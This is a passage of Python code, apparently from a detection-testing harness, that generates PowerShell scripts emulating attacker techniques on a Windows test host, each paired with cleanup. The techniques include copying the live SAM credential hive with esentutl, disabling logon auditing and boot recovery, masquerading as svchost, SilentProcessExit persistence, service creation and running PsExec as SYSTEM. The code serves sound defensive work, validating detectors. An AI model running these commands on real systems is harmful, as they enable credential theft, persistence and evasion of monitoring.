    return (
        "$dll = " + _q(_p(tag, "regasm.dll")) + "\n"
        "$fw = 'C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319'\n"
        "if (-not (Test-Path (Join-Path $fw 'RegAsm.exe'))) { $fw = 'C:\\Windows\\Microsoft.NET\\Framework\\v4.0.30319' }\n"
        "$regasm = Join-Path $fw 'RegAsm.exe'\n"
        "if ((Test-Path $dll) -and (Test-Path $regasm)) { & $regasm /u $dll 2>&1 | Out-Null }\n"
        "foreach ($k in @(" + ",".join(_q(k) for k in keys) + ")) { if (Test-Path $k) { "
        "Remove-Item -Path $k -Recurse -Force -ErrorAction SilentlyContinue } }\n"
        "foreach ($p in @(" + ",".join(_q(f) for f in files) + ")) { if (Test-Path $p) { "
        "Remove-Item -Force $p -ErrorAction SilentlyContinue } }\n"
        "@{ removed = $true } | ConvertTo-Json -Compress\n"
    )


def _silent_process_exit_execute(params):
    tag = params["tag"]
    key = _ifeo_key("notepad.exe")
    sub = key + "\\SilentProcessExit"
    bat, marker = _p(tag, "silentexit.cmd"), _p(tag, "silentexit.marker")
    prev = _p(tag, "silentexit.prev")
    return (
        _h() +
        "$key = " + _q(key) + "\n"
        "$sub = " + _q(sub) + "\n"
        "$bat = " + _q(bat) + "\n"
        "$marker = " + _q(marker) + "\n"
        "$prevfile = " + _q(prev) + "\n"
        "$r = [ordered]@{ technique = 'silent_process_exit'; key = $sub }\n"
        "New-Item -ItemType Directory -Force -Path (Split-Path $bat) | Out-Null\n"
        "if (Test-Path $marker) { Remove-Item -Force $marker -ErrorAction SilentlyContinue }\n"
        "$body = \"@echo off`r`necho silentexit-" + tag + ">\" + $marker + \"`r`n\"\n"
        "Set-Content -Path $bat -Value $body -Encoding ASCII\n"
        "try {\n"
        "  $old = (Get-ItemProperty -Path $key -Name GlobalFlag -ErrorAction SilentlyContinue).GlobalFlag\n"
        "  if ($null -ne $old) { Set-Content -Path $prevfile -Value $old -Encoding ASCII }\n"
        "  New-Item -Path $sub -Force | Out-Null\n"
        "  Set-ItemProperty -Path $sub -Name MonitorProcess -Value ('\"C:\\Windows\\System32\\cmd.exe\" /c \"' + $bat + '\"')\n"
        "  Set-ItemProperty -Path $sub -Name ReportingMode -Value 0 -Type DWord\n"
        "  Set-ItemProperty -Path $key -Name GlobalFlag -Value 0x200 -Type DWord\n"
        "  $r.key_set = $true\n"
        "} catch { $r.key_set = $false; $r.exec_error = $_.Exception.Message }\n"
        # The analytic is the key write. On this Win10 19045 build the kernel does not
        # raise the silent-exit notification even for a process that exits on its own,
        # so the monitor launch is reported as configured, not as executed.
        "if ($r.key_set) {\n"
        "  $np = Start-Process -FilePath 'notepad.exe' -PassThru -WindowStyle Hidden -ErrorAction SilentlyContinue\n"
        "  Start-Sleep -Seconds 3\n"
        "  if ($np -and -not $np.HasExited) { Stop-Process -Id $np.Id -Force -ErrorAction SilentlyContinue }\n"
        "}\n"
        "Start-Sleep -Seconds 5\n"
        "$r.marker_created = Test-Path $marker\n"
        "if ($r.marker_created) { $r.result = 'SilentProcessExit monitor ran on process exit' }\n"
        "elseif ($r.key_set) { $r.result = 'SilentProcessExit MonitorProcess + GlobalFlag configured (monitor did not launch)' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _silent_process_exit_cleanup(params):
    tag = params["tag"]
    key = _ifeo_key("notepad.exe")
    sub = key + "\\SilentProcessExit"
    prev = _p(tag, "silentexit.prev")
    files = ",".join(_q(f) for f in (_p(tag, "silentexit.cmd"),
                                     _p(tag, "silentexit.marker")))
    return (
        "$key = " + _q(key) + "\n"
        "$sub = " + _q(sub) + "\n"
        "$prevfile = " + _q(prev) + "\n"
        "if (Test-Path $sub) { Remove-Item -Path $sub -Recurse -Force -ErrorAction SilentlyContinue }\n"
        "if (Test-Path $key) {\n"
        "  if (Test-Path $prevfile) {\n"
        "    $v = [int](Get-Content $prevfile -ErrorAction SilentlyContinue)\n"
        "    Set-ItemProperty -Path $key -Name GlobalFlag -Value $v -Type DWord\n"
        "  } else { Remove-ItemProperty -Path $key -Name GlobalFlag -ErrorAction SilentlyContinue }\n"
        "  $names = @((Get-Item $key).GetValueNames())\n"
        "  $subs = @(Get-ChildItem $key -ErrorAction SilentlyContinue)\n"
        "  if ($names.Count -eq 0 -and $subs.Count -eq 0) { Remove-Item -Path $key -Force -ErrorAction SilentlyContinue }\n"
        "}\n"
        "foreach ($p in @(" + files + "," + _q(prev) + ")) { if (Test-Path $p) { "
        "Remove-Item -Force $p -ErrorAction SilentlyContinue } }\n"
        "@{ removed = $true } | ConvertTo-Json -Compress\n"
    )


def _masquerade_copy_execute(params):
    tag = params["tag"]
    exe, bat, marker = (_p(tag, "svchost.exe"), _p(tag, "masquerade.cmd"),
                        _p(tag, "masquerade.marker"))
    return (
        _h() +
        "$exe = " + _q(exe) + "\n"
        "$bat = " + _q(bat) + "\n"
        "$marker = " + _q(marker) + "\n"
        "$r = [ordered]@{ technique = 'masquerade_copy'; exe = $exe }\n"
        "New-Item -ItemType Directory -Force -Path (Split-Path $exe) | Out-Null\n"
        "if (Test-Path $marker) { Remove-Item -Force $marker -ErrorAction SilentlyContinue }\n"
        "$body = \"@echo off`r`necho masquerade-" + tag + ">\" + $marker + \"`r`n\"\n"
        "Set-Content -Path $bat -Value $body -Encoding ASCII\n"
        "try { Copy-Item -Path 'C:\\Windows\\System32\\cmd.exe' -Destination $exe -Force -ErrorAction Stop; "
        "$r.copied = (Test-Path $exe) } catch { $r.copied = $false; $r.exec_error = $_.Exception.Message }\n"
        "if ($r.copied) {\n"
        "  try { & $exe /c $bat 2>&1 | Out-Null; $r.rc = $LASTEXITCODE; $r.executed = $true } "
        "catch { $r.executed = $false; $r.exec_error = $_.Exception.Message }\n"
        "}\n"
        "Start-Sleep -Seconds 2\n"
        "$r.marker_created = Test-Path $marker\n"
        "if ($r.marker_created) { $r.result = 'cmd.exe copy named svchost.exe ran the child' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _masquerade_cleanup(params):
    return _rm_cleanup(lambda p: [_p(p["tag"], "svchost.exe"),
                                  _p(p["tag"], "masquerade.cmd"),
                                  _p(p["tag"], "masquerade.marker")])(params)


def _bits_job_execute(params):
    tag = params["tag"]
    job = f"logsim-{tag}"
    bat, marker = _p(tag, "bits.cmd"), _p(tag, "bits.marker")
    dst = _p(tag, "bits-dst.txt")
    return (
        _h() +
        "$job = " + _q(job) + "\n"
        "$bat = " + _q(bat) + "\n"
        "$marker = " + _q(marker) + "\n"
        "$dst = " + _q(dst) + "\n"
        "$r = [ordered]@{ technique = 'bits_job'; job = $job }\n"
        "New-Item -ItemType Directory -Force -Path (Split-Path $bat) | Out-Null\n"
        "if (Test-Path $marker) { Remove-Item -Force $marker -ErrorAction SilentlyContinue }\n"
        "$body = \"@echo off`r`necho bits-" + tag + ">\" + $marker + \"`r`n\"\n"
        "Set-Content -Path $bat -Value $body -Encoding ASCII\n"
        "& bitsadmin.exe /cancel $job 2>&1 | Out-Null\n"
        "try {\n"
        "  & bitsadmin.exe /create $job 2>&1 | Out-Null\n"
        "  $r.created = ($LASTEXITCODE -eq 0)\n"
        "  if ($r.created) {\n"
        "    & bitsadmin.exe /addfile $job 'http://127.0.0.1:1/logsim.txt' $dst 2>&1 | Out-Null\n"
        "    & bitsadmin.exe /setnotifycmdline $job 'cmd.exe' ('/c ' + $bat) 2>&1 | Out-Null\n"
        "    $r.notify_set = ($LASTEXITCODE -eq 0)\n"
        "    & bitsadmin.exe /resume $job 2>&1 | Out-Null\n"
        "    Start-Sleep -Seconds 8\n"
        "    & bitsadmin.exe /complete $job 2>&1 | Out-Null\n"
        "  }\n"
        "} catch { $r.exec_error = $_.Exception.Message }\n"
        "Start-Sleep -Seconds 3\n"
        "$r.marker_created = Test-Path $marker\n"
        "& bitsadmin.exe /cancel $job 2>&1 | Out-Null\n"
        "if ($r.created) { $r.result = 'BITS job created with a notify command, then cancelled' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _bits_cleanup(params):
    tag = params["tag"]
    return (
        "& bitsadmin.exe /cancel " + _q(f"logsim-{tag}") + " 2>&1 | Out-Null\n"
        + _rm_cleanup(lambda p: [_p(p["tag"], "bits.cmd"),
                                 _p(p["tag"], "bits.marker"),
                                 _p(p["tag"], "bits-dst.txt")])(params)
    )


# The canonical EICAR test string: every AV/file-reputation engine flags it and it is
# inert by design. Written, never executed -- the write is what the agent evaluates.
EICAR_TEST_STRING = (
    r"X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"
)


def _eicar_drop_execute(params):
    tag = params["tag"]
    f = _p(tag, "eicar.com")
    return (
        _h() +
        "$f = " + _q(f) + "\n"
        "$eicar = " + _q(EICAR_TEST_STRING) + "\n"
        "$r = [ordered]@{ technique = 'eicar_drop'; file = $f }\n"
        "New-Item -ItemType Directory -Force -Path (Split-Path $f) | Out-Null\n"
        # One EICAR carrier at a time: clear earlier runs' files first.
        "Get-ChildItem -Path (Split-Path $f) -Filter 'logsim-*-eicar.com' -ErrorAction SilentlyContinue | "
        "Remove-Item -Force -ErrorAction SilentlyContinue\n"
        "try { [IO.File]::WriteAllText($f, $eicar); $r.written = $true } "
        "catch { $r.written = $false; $r.exec_error = $_.Exception.Message }\n"
        "Start-Sleep -Seconds 5\n"
        "$r.present = Test-Path $f\n"
        "if ($r.present) {\n"
        "  $r.bytes = (Get-Item $f).Length\n"
        "  try { $r.sha256 = (Get-FileHash -Path $f -Algorithm SHA256).Hash.ToLower() } catch {}\n"
        "}\n"
        "if ($r.present) { $r.result = 'EICAR test file on disk (inert; left for agent analysis)' }\n"
        "else { $r.result = 'EICAR test file was removed on write (agent/AV quarantine)' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _eicar_cleanup(params):
    return _rm_cleanup(lambda p: [_p(p["tag"], "eicar.com")])(params)


def _certutil_urlcache_execute(params):
    tag = params["tag"]
    out = _p(tag, "urlcache.txt")
    url = "http://example.com/"
    return (
        _h() +
        "$out = " + _q(out) + "\n"
        "$url = " + _q(url) + "\n"
        "$r = [ordered]@{ technique = 'certutil_urlcache'; url = $url; out = $out }\n"
        "New-Item -ItemType Directory -Force -Path (Split-Path $out) | Out-Null\n"
        "if (Test-Path $out) { Remove-Item -Force $out -ErrorAction SilentlyContinue }\n"
        "try {\n"
        "  $p = Start-Process -FilePath 'certutil.exe' -ArgumentList '-urlcache','-f',$url,$out "
        "-PassThru -WindowStyle Hidden -ErrorAction Stop\n"
        "  $r.started = $true\n"
        "  try { Wait-Process -Id $p.Id -Timeout 20 -ErrorAction Stop } "
        "catch { if (-not $p.HasExited) { Stop-Process -Id $p.Id -Force -ErrorAction SilentlyContinue } }\n"
        "} catch { $r.started = $false; $r.exec_error = $_.Exception.Message }\n"
        "Start-Sleep -Seconds 2\n"
        "$r.downloaded = Test-Path $out\n"
        "if ($r.downloaded) { $r.bytes = (Get-Item $out).Length }\n"
        "if ($r.started) { $r.result = 'certutil -urlcache -f download attempted' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _urlcache_cleanup(params):
    return _rm_cleanup(lambda p: [_p(p["tag"], "urlcache.txt")])(params)


def _pktmon_capture_execute(params):
    tag = params["tag"]
    etl = _p(tag, "capture.etl")
    return (
        _h() +
        "$etl = " + _q(etl) + "\n"
        "$r = [ordered]@{ technique = 'pktmon_capture'; etl = $etl }\n"
        "New-Item -ItemType Directory -Force -Path (Split-Path $etl) | Out-Null\n"
        "& pktmon.exe filter add LogSim -p 445 -t tcp 2>&1 | Out-Null\n"
        "& pktmon.exe start --capture --pkt-size 64 --file-name $etl 2>&1 | Out-Null\n"
        "$r.started = ($LASTEXITCODE -eq 0)\n"
        "Start-Sleep -Seconds 6\n"
        "& pktmon.exe stop 2>&1 | Out-Null\n"
        "$r.stopped = ($LASTEXITCODE -eq 0)\n"
        "& pktmon.exe filter remove 2>&1 | Out-Null\n"
        "Start-Sleep -Seconds 2\n"
        "$r.capture_created = Test-Path $etl\n"
        "if ($r.capture_created) { $r.bytes = (Get-Item $etl).Length }\n"
        "if ($r.started) { $r.result = 'pktmon packet capture started and stopped' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _pktmon_cleanup(params):
    return (
        "& pktmon.exe stop 2>&1 | Out-Null\n"
        "& pktmon.exe filter remove 2>&1 | Out-Null\n"
        + _rm_cleanup(lambda p: [_p(p["tag"], "capture.etl")])(params)
    )


def _bcdedit_recovery_execute(params):
    return (
        _h() +
        "$r = [ordered]@{ technique = 'bcdedit_recovery' }\n"
        "try { & bcdedit.exe /set '{default}' recoveryenabled No 2>&1 | Out-Null; "
        "$r.disabled = ($LASTEXITCODE -eq 0) } "
        "catch { $r.disabled = $false; $r.exec_error = $_.Exception.Message }\n"
        "Start-Sleep -Seconds 2\n"
        "try { & bcdedit.exe /set '{default}' recoveryenabled Yes 2>&1 | Out-Null; "
        "$r.reverted = ($LASTEXITCODE -eq 0) } catch { $r.reverted = $false }\n"
        "$enum = (& bcdedit.exe /enum '{current}' 2>&1 | Out-String)\n"
        "$r.recovery_enabled = ($enum -match 'recoveryenabled\\s+Yes')\n"
        "if (-not $r.recovery_enabled) { $r.exec_error = 'recoveryenabled did not read back Yes -- check bcdedit manually' }\n"
        "if ($r.disabled) { $r.result = 'recovery disabled then re-enabled' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _auditpol_disable_execute(params):
    return (
        _h() +
        "$r = [ordered]@{ technique = 'auditpol_disable'; subcategory = 'Logon' }\n"
        "try { & auditpol.exe /set /subcategory:'Logon' /success:disable /failure:disable 2>&1 | Out-Null; "
        "$r.disabled = ($LASTEXITCODE -eq 0) } "
        "catch { $r.disabled = $false; $r.exec_error = $_.Exception.Message }\n"
        "Start-Sleep -Seconds 2\n"
        "try { & auditpol.exe /set /subcategory:'Logon' /success:enable /failure:enable 2>&1 | Out-Null; "
        "$r.reverted = ($LASTEXITCODE -eq 0) } catch { $r.reverted = $false }\n"
        "$r.setting = ((& auditpol.exe /get /subcategory:'Logon' 2>&1 | Out-String).Trim())\n"
        "if (-not $r.reverted) { $r.exec_error = 'Logon auditing may be left disabled -- re-enable it manually' }\n"
        "if ($r.disabled) { $r.result = 'Logon audit policy disabled then restored' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


# ══════════════════════════════════════════════════════════════════════════════
# Tranche 3 -- staged hacktools (Kickstarter Stage-ExtraTools)
#
# The download/write of a known hacktool is itself a detection class this tenant has
# never exercised, and running it adds the execution-side verdict. Every payload
# reports `missing` (and judges False) when the tool was not staged, so "not staged"
# is never mistaken for "the detector missed it".
# ══════════════════════════════════════════════════════════════════════════════

def _tool_guard(tool_path: str) -> str:
    """Missing-tool early exit shared by the staged payloads (prints one JSON line)."""
    return (
        "$exe = " + _q(tool_path) + "\n"
        "if (-not (Test-Path $exe)) { @{ tool = (Split-Path $exe -Leaf); missing = $true } "
        "| ConvertTo-Json -Compress; return }\n"
    )


def _tool_judge(label: str, tool: str):
    def judge(rc, out):
        if not out:
            return False, f"no result from payload (rc={rc})"
        if out.get("missing"):
            return False, (f"{tool} not staged on the box -- run the Kickstarter "
                           "(Stage-ExtraTools) or copy it to " + TOOLS_DIR)
        if out.get("exec_error") and not out.get("result"):
            return True, f"{label} attempted — {str(out['exec_error'])[:100]}"
        return True, f"{label}: {out.get('result') or 'executed'}"
    return judge


def _psexec_local_execute(params):
    tag = params["tag"]
    bat, marker = _p(tag, "psexec.cmd"), _p(tag, "psexec.marker")
    return (
        _h() +
        _tool_guard(PSEXEC) +
        "$bat = " + _q(bat) + "\n"
        "$marker = " + _q(marker) + "\n"
        "$r = [ordered]@{ technique = 'psexec_local'; exe = $exe; bat = $bat }\n"
        "New-Item -ItemType Directory -Force -Path (Split-Path $bat) | Out-Null\n"
        "if (Test-Path $marker) { Remove-Item -Force $marker -ErrorAction SilentlyContinue }\n"
        "$body = \"@echo off`r`necho psexec-" + tag + ">\" + $marker + \"`r`n\"\n"
        "Set-Content -Path $bat -Value $body -Encoding ASCII\n"
        "try {\n"
        "  & $exe -accepteula -nobanner -s '\\\\127.0.0.1' cmd.exe /c $bat 2>&1 | Out-Null\n"
        "  $r.rc = $LASTEXITCODE; $r.executed = $true\n"
        "} catch { $r.executed = $false; $r.exec_error = $_.Exception.Message }\n"
        "Start-Sleep -Seconds 4\n"
        "$r.marker_created = Test-Path $marker\n"
        "if ($r.marker_created) { $r.result = 'PsExec ran the command as SYSTEM over the local admin share' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _psexec_cleanup(params):
    files = ",".join(_q(f) for f in (_p(params["tag"], "psexec.cmd"),
                                     _p(params["tag"], "psexec.marker")))
    return (
        "& sc.exe delete PSEXESVC 2>&1 | Out-Null\n"
        "foreach ($p in @(" + files + ")) { if (Test-Path $p) { "
        "Remove-Item -Force $p -ErrorAction SilentlyContinue } }\n"
        "@{ removed = $true } | ConvertTo-Json -Compress\n"
    )


def _nmap_scan_execute(params):
    tag = params["tag"]
    out = _p(tag, "nmap.txt")
    return (
        _h() +
        _tool_guard(NMAP) +
        "$out = " + _q(out) + "\n"
        "$r = [ordered]@{ technique = 'nmap_scan'; out = $out; exe = $exe }\n"
        "New-Item -ItemType Directory -Force -Path (Split-Path $out) | Out-Null\n"
        "try {\n"
        "  & $exe -Pn -sT -p 445,3389,5985,47001 --host-timeout 60s -oN $out 127.0.0.1 2>&1 | Out-Null\n"
        "  $r.rc = $LASTEXITCODE; $r.executed = $true\n"
        "} catch { $r.executed = $false; $r.exec_error = $_.Exception.Message }\n"
        "$r.report = (Test-Path $out) -and "
        "((Get-Content $out -Raw -ErrorAction SilentlyContinue) -match 'Nmap scan report')\n"
        "if ($r.report) { $r.result = 'nmap connect scan of localhost completed' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _nmap_cleanup(params):
    return _rm_cleanup(lambda p: [_p(p["tag"], "nmap.txt")])(params)


def _archive_collected_execute(params):
    tag = params["tag"]
    d, arc = _p(tag, "collect"), _p(tag, "collected.7z")
    return (
        _h() +
        _tool_guard(SEVENZR) +
        "$dir = " + _q(d) + "\n"
        "$arc = " + _q(arc) + "\n"
        "$pw = " + _q(f"Logsim!{tag}") + "\n"
        "$r = [ordered]@{ technique = 'archive_collected'; archive = $arc; exe = $exe }\n"
        "New-Item -ItemType Directory -Force -Path $dir | Out-Null\n"
        "Set-Content -Path (Join-Path $dir 'host.txt') -Value ($env:COMPUTERNAME + ' ' + $env:USERNAME) -Encoding ASCII\n"
        "Set-Content -Path (Join-Path $dir 'net.txt') -Value ((ipconfig /all | Out-String)) -Encoding ASCII\n"
        "Set-Content -Path (Join-Path $dir 'names.txt') -Value "
        "((Get-LocalUser -ErrorAction SilentlyContinue | Select-Object -ExpandProperty Name) -join \"`n\") -Encoding ASCII\n"
        "if (Test-Path $arc) { Remove-Item -Force $arc -ErrorAction SilentlyContinue }\n"
        "try {\n"
        "  & $exe a -t7z ('-p' + $pw) $arc (Join-Path $dir '*') 2>&1 | Out-Null\n"
        "  $r.rc = $LASTEXITCODE; $r.created = (Test-Path $arc)\n"
        "} catch { $r.created = $false; $r.exec_error = $_.Exception.Message }\n"
        "if ($r.created) { $r.bytes = (Get-Item $arc).Length; $r.result = 'collected host data archived with a password' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _archive_cleanup(params):
    return _rm_cleanup(lambda p: [_p(p["tag"], "collected.7z"),
                                  _p(p["tag"], "collect")])(params)


def _plink_auth_execute(params):
    return (
        _h() +
        _tool_guard(PLINK) +
        "$r = [ordered]@{ technique = 'plink_auth'; target = '127.0.0.1:22'; exe = $exe }\n"
        "try {\n"
        "  $o = & $exe -batch -no-antispoof -P 22 -l logsim -pw 'Logsim!bad1' 127.0.0.1 exit 2>&1 | Out-String\n"
        "  $r.rc = $LASTEXITCODE; $r.executed = $true\n"
        "  $r.output = ($o.Trim() -split \"`r?`n\" | Select-Object -First 3) -join ' | '\n"
        "} catch { $r.executed = $false; $r.exec_error = $_.Exception.Message }\n"
        "if ($r.executed) { $r.result = 'plink attempted an SSH login to localhost' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _winpeas_recon_execute(params):
    tag = params["tag"]
    out, errf = _p(tag, "winpeas.txt"), _p(tag, "winpeas.err")
    return (
        _h() +
        _tool_guard(WINPEAS) +
        "$out = " + _q(out) + "\n"
        "$errf = " + _q(errf) + "\n"
        "$r = [ordered]@{ technique = 'winpeas_recon'; out = $out; exe = $exe }\n"
        "try {\n"
        "  $p = Start-Process -FilePath $exe -ArgumentList 'systeminfo' -PassThru "
        "-WindowStyle Hidden -RedirectStandardOutput $out -RedirectStandardError $errf -ErrorAction Stop\n"
        "  $r.started = $true\n"
        "  try { Wait-Process -Id $p.Id -Timeout 90 -ErrorAction Stop } "
        "catch { if (-not $p.HasExited) { Stop-Process -Id $p.Id -Force -ErrorAction SilentlyContinue; "
        "$r.timed_out = $true } }\n"
        "} catch { $r.started = $false; $r.exec_error = $_.Exception.Message }\n"
        "$r.output_bytes = 0\n"
        "if (Test-Path $out) { $r.output_bytes = (Get-Item $out).Length }\n"
        "if ($r.output_bytes -gt 0) { $r.result = ('winPEAS wrote ' + $r.output_bytes + ' bytes of host recon') }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _winpeas_cleanup(params):
    return _rm_cleanup(lambda p: [_p(p["tag"], "winpeas.txt"),
                                  _p(p["tag"], "winpeas.err")])(params)


# ══════════════════════════════════════════════════════════════════════════════
# Tranche 4 -- credential-access and indirect/proxy execution
#
# Four gaps aimed at detectors the tenant runs (Credential Gathering, signed-binary
# proxy) that no earlier story reached. T1003.002 is already covered by the
# `sam_hive_dump` builtin in payloads.py (reg.exe saves SAM/SYSTEM/SECURITY and
# deletes them), so the new story reuses it rather than shipping a duplicate.
# ══════════════════════════════════════════════════════════════════════════════

def _esentutl_copy_execute(params):
    tag = params["tag"]
    # ntds.dit only exists on a domain controller. On a workstation the closest
    # analogue is the live SAM hive: copy the real locked hive through VSS first,
    # then fall back to a scratch ESE file so a refused SAM copy cannot be mistaken
    # for "the payload never ran".
    src, dst = r"C:\Windows\System32\config\SAM", _p(tag, "esent-sam.dit")
    alt, altdst = _p(tag, "esent-src.edb"), _p(tag, "esent-ntds.dit")
    return (
        _h() +
        "$src = " + _q(src) + "\n"
        "$dst = " + _q(dst) + "\n"
        "$alt = " + _q(alt) + "\n"
        "$altdst = " + _q(altdst) + "\n"
        "$r = [ordered]@{ technique = 'esentutl_copy'; source = $src; dest = $dst }\n"
        "New-Item -ItemType Directory -Force -Path (Split-Path $dst) | Out-Null\n"
        "foreach ($p in @($dst,$alt,$altdst)) { if (Test-Path $p) { "
        "Remove-Item -Force $p -ErrorAction SilentlyContinue } }\n"
        "if (Test-Path $src) {\n"
        "  try {\n"
        "    & esentutl.exe /y /vss $src /d $dst 2>&1 | Out-Null\n"
        "    $r.rc = $LASTEXITCODE\n"
        "  } catch { $r.exec_error = $_.Exception.Message }\n"
        "  $r.copied = Test-Path $dst\n"
        "  if ($r.copied) { $r.bytes = (Get-Item $dst).Length }\n"
        "} else { $r.exec_error = 'SAM hive not found' }\n"
        "if (-not $r.copied) {\n"
        "  Set-Content -Path $alt -Value ('logsim-esent-' + " + _q(tag) + ") -Encoding ASCII\n"
        "  try {\n"
        "    & esentutl.exe /y /vss $alt /d $altdst 2>&1 | Out-Null\n"
        "    $r.fallback_rc = $LASTEXITCODE\n"
        "  } catch { $r.fallback_error = $_.Exception.Message }\n"
        "  $r.fallback_copied = Test-Path $altdst\n"
        "  if ($r.fallback_copied) { $r.fallback_bytes = (Get-Item $altdst).Length }\n"
        "}\n"
        "if ($r.copied) { $r.result = 'esentutl /y /vss copied the live SAM hive' }\n"
        "elseif ($r.fallback_copied) { $r.result = 'esentutl /y /vss copied a scratch database (SAM copy refused)' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _esentutl_cleanup(params):
    return _rm_cleanup(lambda p: [_p(p["tag"], "esent-sam.dit"),
                                  _p(p["tag"], "esent-src.edb"),
                                  _p(p["tag"], "esent-ntds.dit")])(params)


def _sc_service_exec_execute(params):
    tag = params["tag"]
    svc = f"logsim-{tag}-svc"
    bat, marker = _p(tag, "service.cmd"), _p(tag, "service.marker")
    return (
        _h() +
        "$svc = " + _q(svc) + "\n"
        "$bat = " + _q(bat) + "\n"
        "$marker = " + _q(marker) + "\n"
        "$cmd = Join-Path $env:SystemRoot 'System32\\cmd.exe'\n"
        "$r = [ordered]@{ technique = 'sc_service_exec'; service = $svc; bat = $bat }\n"
        "New-Item -ItemType Directory -Force -Path (Split-Path $bat) | Out-Null\n"
        "if (Test-Path $marker) { Remove-Item -Force $marker -ErrorAction SilentlyContinue }\n"
        "$body = \"@echo off`r`necho service-" + tag + ">\" + $marker + \"`r`n\"\n"
        "Set-Content -Path $bat -Value $body -Encoding ASCII\n"
        # Every path here is space-free, so sc can store the command unquoted.
        # Start-Process gets the whole sc argument line verbatim; PowerShell 5.1's
        # native-call quoting mangles embedded quotes in an & call.
        "$bin = $cmd + ' /c ' + $bat\n"
        "$r.binpath = $bin\n"
        "try {\n"
        "  $argLine = 'create ' + $svc + ' binPath= \"' + $bin + '\" start= demand obj= LocalSystem'\n"
        "  $cp = Start-Process -FilePath 'sc.exe' -ArgumentList $argLine -PassThru "
        "-WindowStyle Hidden -Wait -ErrorAction Stop\n"
        "  $r.create_rc = $cp.ExitCode\n"
        "} catch { $r.create_rc = -1; $r.exec_error = $_.Exception.Message }\n"
        "$r.created = ((& sc.exe query $svc 2>&1 | Out-String) -notmatch 'FAILED 1060')\n"
        "if ($r.created) {\n"
        "  try {\n"
        "    $p = Start-Process -FilePath 'sc.exe' -ArgumentList 'start',$svc "
        "-PassThru -WindowStyle Hidden -ErrorAction Stop\n"
        "    $r.start_pid = $p.Id\n"
        "    $deadline = (Get-Date).AddSeconds(10)\n"
        "    while (-not $p.HasExited -and (Get-Date) -lt $deadline) { Start-Sleep -Milliseconds 400 }\n"
        "    if (-not $p.HasExited) { Stop-Process -Id $p.Id -Force -ErrorAction SilentlyContinue; "
        "$r.start_timed_out = $true } else { $r.start_rc = $p.ExitCode }\n"
        "  } catch { $r.start_error = $_.Exception.Message }\n"
        "  Start-Sleep -Seconds 3\n"
        "}\n"
        "$r.marker_created = Test-Path $marker\n"
        "& sc.exe stop $svc 2>&1 | Out-Null\n"
        "& sc.exe delete $svc 2>&1 | Out-Null\n"
        "Start-Sleep -Seconds 1\n"
        "$r.deleted = ((& sc.exe query $svc 2>&1 | Out-String) -match 'FAILED 1060')\n"
        "if ($r.marker_created) { $r.result = 'sc.exe created and started a service that ran a child' }\n"
        "elseif ($r.created) { $r.result = 'sc.exe created a service (start did not produce the marker)' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _sc_service_exec_cleanup(params):
    tag = params["tag"]
    svc = f"logsim-{tag}-svc"
    files = [_p(tag, "service.cmd"), _p(tag, "service.marker")]
    return (
        "& sc.exe stop " + _q(svc) + " 2>&1 | Out-Null\n"
        "& sc.exe delete " + _q(svc) + " 2>&1 | Out-Null\n"
        "foreach ($p in @(" + ",".join(_q(f) for f in files) + ")) { if (Test-Path $p) { "
        "Remove-Item -Force $p -ErrorAction SilentlyContinue } }\n"
        "@{ removed = $true } | ConvertTo-Json -Compress\n"
    )


def _sc_service_exec_judge(rc, out):
    if not out:
        return False, f"no result from payload (rc={rc})"
    if out.get("marker_created"):
        return True, ("sc.exe created and started a service that ran a child "
                      f"({out.get('service')}, deleted={out.get('deleted')})")
    if out.get("created"):
        return True, (f"sc.exe created {out.get('service')} but start produced no marker "
                      f"(create_rc={out.get('create_rc')}, start_rc={out.get('start_rc')}, "
                      f"deleted={out.get('deleted')})")
    return True, ("sc create attempted — blocked/failed "
                  f"(create_rc={out.get('create_rc')}, "
                  f"{(str(out.get('exec_error') or ''))[:80]})")


def _odbcconf_regsvr_execute(params):
    # odbcconf is a signed Microsoft binary; /a {REGSVR <dll>} calls the DLL's
    # DllRegisterServer export. Register the already-registered Scripting Runtime
    # (scrrun.dll) in place: idempotent, and unlike registering a copy it cannot
    # repoint the system CLSIDs at a file we later delete.
    dll = r"C:\Windows\System32\scrrun.dll"
    return (
        _h() +
        "$dbc = Join-Path $env:SystemRoot 'System32\\odbcconf.exe'\n"
        "$dll = " + _q(dll) + "\n"
        "$r = [ordered]@{ technique = 'odbcconf_regsvr'; exe = $dbc; dll = $dll }\n"
        "if (-not (Test-Path $dbc)) { $r.setup_error = 'odbcconf.exe not found'; "
        "$r | ConvertTo-Json -Compress; return }\n"
        "if (-not (Test-Path $dll)) { $r.setup_error = 'target COM DLL not found'; "
        "$r | ConvertTo-Json -Compress; return }\n"
        "try {\n"
        "  $action = '{REGSVR ' + $dll + '}'\n"
        # /s is required: without it odbcconf opens a modal error dialog and never
        # returns in session 0 (observed 2026-12-03). /s exits in well under a second.
        "  $o = & $dbc '/s' '/a' $action 2>&1 | Out-String\n"
        "  $r.rc = $LASTEXITCODE; $r.invoked = $true\n"
        "  $r.registered = ($LASTEXITCODE -eq 0)\n"
        "  $r.output = (($o -replace \"`r?`n\", ' ').Trim())\n"
        "} catch { $r.invoked = $false; $r.exec_error = $_.Exception.Message }\n"
        "if ($r.invoked) { $r.result = 'odbcconf invoked DllRegisterServer via REGSVR' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _odbcconf_regsvr_judge(rc, out):
    if not out:
        return False, f"no result from payload (rc={rc})"
    if out.get("setup_error"):
        return False, f"odbcconf setup gap: {out['setup_error']}"
    if out.get("invoked"):
        return True, f"odbcconf REGSVR invoked (rc={out.get('rc')})"
